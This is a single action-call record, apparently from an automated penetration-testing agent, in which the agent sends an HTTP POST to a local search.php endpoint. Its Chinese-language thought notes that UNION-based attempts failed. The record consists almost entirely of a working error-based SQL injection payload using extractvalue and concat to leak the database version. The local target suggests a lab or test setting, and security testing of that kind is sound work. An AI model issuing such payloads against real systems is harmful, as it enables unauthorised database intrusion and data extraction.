# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: UNION 1-4列均失败，切换报错注入extractvalue提取版本信息

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if error message contains version info","directly_call_identifier":"sqli_error_based_extractvalue","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username='/**/AND/**/extractvalue(1,concat(0x7e,version()))--/**/","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"human_readable_thought":"UNION 1-4列均失败，切换报错注入extractvalue提取版本信息","identifier":"sqli_error_based_extractvalue","next_movements":[{"id":"sqli_test_4_columns","op":"done"},{"id":"sqli_error_based_attempt","op":"doing"}]}
```

